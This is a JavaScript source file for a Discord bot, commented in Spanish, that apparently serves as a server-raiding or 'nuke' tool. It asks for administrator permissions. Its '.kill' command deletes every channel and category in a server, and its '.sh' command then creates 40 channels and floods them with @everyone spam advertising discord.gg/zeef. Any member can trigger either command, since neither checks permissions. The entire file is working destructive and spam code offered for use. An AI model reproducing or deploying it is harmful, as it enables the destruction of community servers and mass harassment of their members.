const { Client, GatewayIntentBits, EmbedBuilder, ActivityType, ChannelType } = require('discord.js');

const TOKEN = 'bot_tocken';

const client = new Client({
    intents: [
        GatewayIntentBits.Guilds,
        GatewayIntentBits.GuildMessages,
        GatewayIntentBits.MessageContent,
        GatewayIntentBits.DirectMessages
    ]
});

client.once('ready', () => {
    // Banner ASCII "SHOT BASIC"
    console.log(`
   _____ __  __   ____  ___   _____ ________
  / ___// / / /  / __ )/   | / ___//  _/ ____/
  \\__ \\/ /_/ /  / __  / /| | \\__ \\ / // /     
 ___/ / __  /  / /_/ / ___ |___/ // // /___   
/____/_/ /_/  /_____/_/  |_/____/___/\\____/   
    `);

    const inviteLink = `https://discord.com/api/oauth2/authorize?client_id=${client.user.id}&permissions=8&scope=bot`;

    console.log(`Bot iniciado correctamente como: ${client.user.tag}`);
    console.log(`Invita al bot usando este enlace: ${inviteLink}`);

    client.user.setPresence({
        activities: [{ name: client.user.username, type: ActivityType.Playing }],
        status: 'online',
    });
});

// Borrado por tandas rápidas (3 canales por tanda, pausa de 250ms)
async function deleteChannelGroup(channels, tagPrefix) {
    const deleteBatchSize = 3;

    for (let i = 0; i < channels.length; i += deleteBatchSize) {
        const batch = channels.slice(i, i + deleteBatchSize);

        await Promise.allSettled(
            batch.map(async (channel) => {
                try {
                    await channel.delete();
                    console.log(`[${tagPrefix}] Borrado: ${channel.name}`);
                } catch (err) {
                    console.error(`[${tagPrefix}] No se pudo borrar "${channel.name}": ${err.message}`);
                }
            })
        );

        await new Promise(resolve => setTimeout(resolve, 250));
    }
}

// Borra primero canales normales y luego categorías
async function deleteAllChannels(guild, tagPrefix) {
    const channelsCollection = await guild.channels.fetch();
    const allChannels = [...channelsCollection.values()].filter(Boolean);

    const nonCategories = allChannels.filter(ch => ch.type !== ChannelType.GuildCategory);
    const categories = allChannels.filter(ch => ch.type === ChannelType.GuildCategory);

    console.log(`[${tagPrefix}] Iniciando eliminación rápida en: ${guild.name}`);

    await deleteChannelGroup(nonCategories, tagPrefix);
    await deleteChannelGroup(categories, tagPrefix);
}

// Envía mensajes a canales aleatorios ya creados (8 canales simultáneos)
async function sendRandomChannelMessages(createdChannels, messagedChannelIds, spamMessage, count = 8) {
    if (createdChannels.length === 0) return;

    const sendTasks = [];
    for (let i = 0; i < count; i++) {
        const randomIndex = Math.floor(Math.random() * createdChannels.length);
        const targetChannel = createdChannels[randomIndex];

        sendTasks.push(
            targetChannel.send(spamMessage)
                .then(() => {
                    messagedChannelIds.add(targetChannel.id);
                    console.log(`[SH-MSG] Mensaje aleatorio enviado en: ${targetChannel.id}`);
                })
                .catch(err => console.error(`[SH-MSG] Error al enviar mensaje en ${targetChannel.id}: ${err.message}`))
        );
    }

    await Promise.allSettled(sendTasks);
}

client.on('messageCreate', async (message) => {
    if (message.author.bot) return;

    const content = message.content.trim().toLowerCase();

    // Comando .cmds
    if (content === '.cmds') {
        const cmdsEmbed = new EmbedBuilder()
            .setTitle('Lista de Comandos Disponibles')
            .setColor('#2b2d31')
            .setDescription('Comandos disponibles actualmente:')
            .addFields(
                { name: '`.cmds`', value: 'Envía esta lista de comandos por mensaje privado.' },
                { name: '`.kill`', value: 'Borra canales y categorías rápido, luego crea el canal final.' },
                { name: '`.SH`', value: 'Borra canales, crea 40 canales ̶Z̶e̶e̶f̶s̶t̶o̶r̶e̶ ̶🤡 enviando mensajes en tandas de 8.' }
            )
            .setFooter({ text: client.user.username, iconURL: client.user.displayAvatarURL() })
            .setTimestamp();

        try {
            await message.author.send({ embeds: [cmdsEmbed] });
            await message.reply('Te envié los comandos por privado.').catch(() => null);
        } catch (error) {
            console.error(`Error al enviar MD a ${message.author.tag}:`, error);
            await message.reply('No pude enviarte un MD. Revisa tu privacidad.').catch(() => null);
        }
    }

    // Comando .kill
    if (content === '.kill') {
        if (!message.guild) {
            return message.reply('Este comando solo funciona dentro de un servidor.').catch(() => null);
        }

        try {
            await deleteAllChannels(message.guild, 'KILL');

            const newChannel = await message.guild.channels.create({
                name: '̶K̶i̶l̶l̶e̶d̶ ̶b̶a̶b̶y̶',
                type: ChannelType.GuildText
            });

            console.log(`[KILL] Canal creado: ${newChannel.name}`);
            await newChannel.send('Domado perra discord.gg/zeef');
        } catch (error) {
            console.error('[KILL] Error durante la ejecución:', error);
        }
    }

    // Comando .SH
    if (content === '.sh') {
        if (!message.guild) {
            return message.reply('Este comando solo funciona dentro de un servidor.').catch(() => null);
        }

        const channelName = '̶Z̶e̶e̶f̶s̶t̶o̶r̶e̶ ̶🤡';
        const spamMessage = '**Domado perra** discord.gg/zeef ||@everyone @here||';
        const totalChannels = 40;
        const batchSize = 8;

        const createdChannels = [];
        const messagedChannelIds = new Set();

        try {
            await deleteAllChannels(message.guild, 'SH');

            console.log(`[SH] Iniciando creación rápida de ${totalChannels} canales en: ${message.guild.name}`);

            for (let i = 0; i < totalChannels; i += batchSize) {
                const currentBatch = [];

                for (let j = 0; j < batchSize && (i + j) < totalChannels; j++) {
                    const indexNumber = i + j + 1;
                    currentBatch.push(
                        message.guild.channels.create({
                            name: channelName,
                            type: ChannelType.GuildText
                        })
                            .then(ch => {
                                createdChannels.push(ch);
                                console.log(`[SH] Creado canal (${indexNumber}/${totalChannels}): ${ch.name}`);
                            })
                            .catch(err => console.error(`[SH] Error al crear canal: ${err.message}`))
                    );
                }

                await Promise.allSettled(currentBatch);

                // Envío en 8 canales aleatorios tan pronto como existan 3 o más canales
                if (createdChannels.length >= 3) {
                    await sendRandomChannelMessages(createdChannels, messagedChannelIds, spamMessage, 8);
                }

                await new Promise(resolve => setTimeout(resolve, 200));
            }

            // Barrido final para asegurar que los 40 canales tengan al menos un mensaje
            const remainingChannels = createdChannels.filter(ch => !messagedChannelIds.has(ch.id));
            console.log(`[SH] Verificación final: ${remainingChannels.length} canales faltan por recibir mensaje.`);

            for (let i = 0; i < remainingChannels.length; i += batchSize) {
                const finalBatch = remainingChannels.slice(i, i + batchSize);
                await Promise.allSettled(
                    finalBatch.map(ch =>
                        ch.send(spamMessage)
                            .then(() => {
                                messagedChannelIds.add(ch.id);
                                console.log(`[SH-FINAL] Mensaje asegurado en canal: ${ch.id}`);
                            })
                            .catch(err => console.error(`[SH-FINAL] Error en canal ${ch.id}: ${err.message}`))
                    )
                );
                await new Promise(resolve => setTimeout(resolve, 200));
            }

            console.log(`[SH] Proceso completado. Mensajes en ${messagedChannelIds.size}/${createdChannels.length} canales.`);
        } catch (error) {
            console.error('[SH] Error durante la ejecución:', error);
        }
    }
});

client.login(TOKEN);
